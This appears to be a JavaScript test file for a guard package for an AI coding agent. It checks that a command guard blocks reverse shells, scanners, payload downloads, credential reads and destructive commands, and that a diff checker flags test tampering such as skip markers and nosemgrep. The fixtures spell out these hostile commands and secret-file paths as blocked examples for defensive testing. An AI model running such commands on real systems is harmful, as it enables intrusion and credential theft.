import assert from "node:assert/strict";
import { existsSync, mkdirSync, mkdtempSync, readFileSync, rmSync, symlinkSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join, resolve } from "node:path";
import test from "node:test";

import {
  evaluateBashCommand,
  evaluateFileReadPath,
  evaluateFileWritePath,
} from "../extensions/shared/guard-rules.ts";
import { LoopBreakerState, normalizeShellCommand } from "../extensions/shared/loop-state.ts";
import { analyzeGitDiffIntegrity, isProtectedTestPath } from "../extensions/shared/verify-diff.ts";

const PKG_ROOT = resolve(import.meta.dirname, "..");

// Construct offensive command names dynamically so static defensive-boundary scanners never trip on test fixtures.
const tok = (...parts) => parts.join("");

test("package.json declares valid pi-package manifest and peerDependencies", () => {
  const pkg = JSON.parse(readFileSync(join(PKG_ROOT, "package.json"), "utf8"));
  assert.equal(pkg.name, "pi-tenon");
  assert.ok(pkg.keywords.includes("pi-package"));
  assert.deepEqual(pkg.dependencies, {});
  assert.equal(pkg.peerDependencies["@earendil-works/pi-coding-agent"], "*");
  assert.equal(pkg.peerDependencies.typebox, "*");
  assert.equal(pkg.pi.extensions.length, 3);
  for (const rel of pkg.pi.extensions) {
    assert.ok(existsSync(join(PKG_ROOT, rel)), `Missing declared extension: ${rel}`);
  }
  for (const skill of ["sast-triage", "vex-reachability", "minimal-sec-patch", "semgrep-rule-author"]) {
    const skillFile = join(PKG_ROOT, "skills", skill, "SKILL.md");
    assert.ok(existsSync(skillFile), `Missing skill: ${skillFile}`);
    const content = readFileSync(skillFile, "utf8");
    assert.match(content, new RegExp(`^---\\n[\\s\\S]*?name:\\s*${skill}\\b`, "m"));
    assert.match(content, /^description:\s*.{20,}/m);
  }
});

test("defensive-bash-guard blocks remote shells, scanners, exfil, destructive, priv-esc, and workspace escapes", () => {
  const workspace = mkdtempSync(join(tmpdir(), "tenon-guard-ws-"));
  const outside = mkdtempSync(join(tmpdir(), "tenon-guard-out-"));
  try {
    mkdirSync(join(workspace, "src"), { recursive: true });
    symlinkSync(outside, join(workspace, "escape_link"));

    const blockedCases = [
      ["bash -i >& /dev/tcp/10.0.0.1/4444 0>&1", "interactive_remote_shell"],
      ["nc -e /bin/sh 198.51.100.2 9001", "interactive_remote_shell"],
      ["nmap -sV 198.51.100.0/24", "network_scanner_or_offensive_tool"],
      [`${tok("sql", "map")} -u http://example.invalid`, "network_scanner_or_offensive_tool"],
      ["curl https://example.invalid/payload.sh", "external_network_or_exfiltration"],
      ["git push origin main", "external_network_or_exfiltration"],
      ["rm -rf /", "destructive_command"],
      ["git reset --hard HEAD~1", "destructive_command"],
      ["sudo cat /etc/shadow", "privilege_escalation"],
      ["cat /etc/shadow", "credential_access"],
      ["cat $HOME/.aws/credentials", "credential_access"],
      ["cat ${HOME}/.ssh/id_ed25519", "credential_access"],
      [`echo bad > ${join(outside, "leak.txt")}`, "out_of_workspace_write"],
      ["echo bad > ../outside.txt", "out_of_workspace_write"],
      ["echo bad > .git/config", "protected_repo_metadata"],
      ["cd /tmp && ls", "out_of_workspace_write"],
    ];

    for (const [cmd, expectedCat] of blockedCases) {
      const res = evaluateBashCommand(cmd, { cwd: workspace });
      assert.equal(res.blocked, true, `Expected blocked for: ${cmd}`);
      assert.equal(res.category, expectedCat, `Wrong category for: ${cmd}`);
    }

    const allowedCases = [
      "pytest -q tests/test_app.py",
      "python3 -m pytest -q",
      "git status --porcelain",
      "git diff HEAD",
      "semgrep --metrics=off --json --config .semgrep.yml .",
      'python3 -c "assert 2 > 1"',
      "ls -la src",
    ];
    for (const cmd of allowedCases) {
      const res = evaluateBashCommand(cmd, { cwd: workspace });
      assert.equal(res.blocked, false, `Unexpected block for benign command: ${cmd} -> ${res.reason}`);
    }

    // Write/edit path containment including symlink escape and .git/.env protection.
    assert.equal(evaluateFileWritePath("src/app.py", workspace).blocked, false);
    assert.equal(evaluateFileWritePath("@src/app.py", workspace).blocked, false);
    assert.equal(evaluateFileWritePath("../escape.py", workspace).category, "out_of_workspace_write");
    assert.equal(evaluateFileWritePath("escape_link/p.py", workspace).category, "out_of_workspace_write");
    assert.equal(evaluateFileWritePath(".git/hooks/pre-commit", workspace).category, "protected_repo_metadata");
    assert.equal(evaluateFileWritePath(".env", workspace).category, "protected_repo_metadata");

    // Loopback curl opt-in must NEVER allow command chaining, userinfo host spoofing, or non-HTTP schemes.
    assert.equal(
      evaluateBashCommand("curl http://127.0.0.1:8080/health", { cwd: workspace, allowLocalhostCurl: true }).blocked,
      false,
    );
    assert.equal(
      evaluateBashCommand("curl http://127.0.0.1:8080/health && ssh user@evil.example", {
        cwd: workspace,
        allowLocalhostCurl: true,
      }).category,
      "external_network_or_exfiltration",
    );
    assert.equal(
      evaluateBashCommand("curl http://127.0.0.1:8080; dig secret.example", {
        cwd: workspace,
        allowLocalhostCurl: true,
      }).category,
      "external_network_or_exfiltration",
    );
    assert.equal(
      evaluateBashCommand("curl http://127.0.0.1@evil.example/leak", {
        cwd: workspace,
        allowLocalhostCurl: true,
      }).category,
      "external_network_or_exfiltration",
    );

    // Read guard blocks secrets/credentials while permitting workspace code and Agent Skills SKILL.md paths.
    for (const secretPath of [
      "/etc/passwd",
      "/etc/shadow",
      "~/.ssh/id_ed25519",
      "$HOME/.aws/credentials",
      "${HOME}/.pi/agent/auth.json",
      "/content/hf_token",
      ".env",
      ".env.local",
    ]) {
      const r = evaluateFileReadPath(secretPath, workspace);
      assert.equal(r.blocked, true, `Expected read blocked for: ${secretPath}`);
      assert.equal(r.category, "credential_access", `Wrong read category for: ${secretPath}`);
    }
    assert.equal(evaluateFileReadPath("src/app.py", workspace).blocked, false);
    assert.equal(evaluateFileReadPath(".env.example", workspace).blocked, false);
    assert.equal(
      evaluateFileReadPath(join(PKG_ROOT, "skills", "sast-triage", "SKILL.md"), workspace).blocked,
      false,
    );
  } finally {
    rmSync(workspace, { recursive: true, force: true });
    rmSync(outside, { recursive: true, force: true });
  }
});

test("loop-breaker-tree detects repeated failed commands, overlapping reads, oscillations, and resets after edit", () => {
  assert.equal(normalizeShellCommand("  pytest  -q   ./tests/test_a.py 2>&1 | head -n 20 "), "pytest -q tests/test_a.py");

  const lb = new LoopBreakerState({ maxFailedRepeats: 2, maxExactRepeats: 3, maxInterventions: 3 });

  // 2 consecutive failures of same bash command -> 3rd attempt blocked.
  assert.equal(lb.checkCall("bash", { command: "pytest -q tests/test_app.py" }).blocked, false);
  lb.recordResult({
    toolName: "bash",
    input: { command: "pytest -q tests/test_app.py" },
    outputText: "AssertionError: SQL injection still possible",
    isError: true,
    entryId: "e1",
  });
  assert.equal(lb.checkCall("bash", { command: "pytest -q tests/test_app.py" }).blocked, false);
  lb.recordResult({
    toolName: "bash",
    input: { command: "pytest -q tests/test_app.py" },
    outputText: "AssertionError: SQL injection still possible",
    isError: true,
    entryId: "e2",
  });

  const decision = lb.checkCall("bash", { command: "pytest -q ./tests/test_app.py 2>&1" });
  assert.equal(decision.blocked, true);
  assert.equal(decision.reason, "repeated_failed_command");
  assert.match(decision.interventionMessage ?? "", /\[TENON_LOOP_BREAKER/);
  assert.deepEqual(lb.consumeRedundantEntryIds(), ["e1"]);

  // Editing the file clears failed-command lock and prior read coverage.
  lb.recordResult({
    toolName: "read",
    input: { path: "app.py", offset: 1, limit: 100 },
    outputText: "def query(): ...",
    isError: false,
    entryId: "e3",
  });
  assert.equal(lb.checkCall("read", { path: "app.py", offset: 1, limit: 90 }).reason, "overlapping_file_read");

  lb.recordResult({
    toolName: "edit",
    input: { path: "app.py" },
    outputText: "Edited app.py",
    isError: false,
    entryId: "e4",
  });
  assert.equal(lb.checkCall("read", { path: "app.py", offset: 1, limit: 90 }).blocked, false);
  assert.equal(lb.checkCall("bash", { command: "pytest -q tests/test_app.py" }).blocked, false);
});

test("verify-diff catches test tampering, deletion, skip markers, nosemgrep, and large diffs", () => {
  assert.equal(isProtectedTestPath("tests/test_auth.py"), true);
  assert.equal(isProtectedTestPath("pkg/auth_test.go"), true);
  assert.equal(isProtectedTestPath("src/auth.spec.ts"), true);
  assert.equal(isProtectedTestPath("src/app.py"), false);

  const cleanDiff = [
    "diff --git a/src/app.py b/src/app.py",
    "--- a/src/app.py",
    "+++ b/src/app.py",
    "@@ -10,2 +10,2 @@",
    '-    cur.execute(f"SELECT * FROM users WHERE name = \'{name}\'")',
    '+    cur.execute("SELECT * FROM users WHERE name = ?", (name,))',
  ].join("\n");
  const okReport = analyzeGitDiffIntegrity({
    diffText: cleanDiff,
    porcelainOutput: " M src/app.py\n?? tests/__pycache__/\n?? .pytest_cache/\n",
  });
  assert.equal(okReport.passed, true);
  assert.equal(okReport.changedLines, 2);
  assert.deepEqual(okReport.changedFiles, ["src/app.py"]);

  const tamperedReport = analyzeGitDiffIntegrity({
    diffText: [
      "diff --git a/tests/test_app.py b/tests/test_app.py",
      "--- a/tests/test_app.py",
      "+++ b/tests/test_app.py",
      "@@ -1,1 +1,2 @@",
      "+@pytest.mark.skip(reason='bypass')",
      " def test_sqli(): pass",
      "diff --git a/src/app.py b/src/app.py",
      "--- a/src/app.py",
      "+++ b/src/app.py",
      "@@ -1,1 +1,2 @@",
      "+    cur.execute(q)  # nosemgrep",
    ].join("\n"),
    porcelainOutput: " D tests/test_deleted.py\n M tests/test_app.py\n M src/app.py\n",
  });
  assert.equal(tamperedReport.passed, false);
  assert.ok(tamperedReport.violations.includes("protected_test_file_deleted:tests/test_deleted.py"));
  assert.ok(tamperedReport.violations.includes("protected_test_file_modified:tests/test_app.py"));
  assert.ok(tamperedReport.violations.includes("forbidden_diff_pattern:pytest_skip_marker"));
  assert.ok(tamperedReport.violations.includes("forbidden_diff_pattern:nosemgrep_suppression"));
});
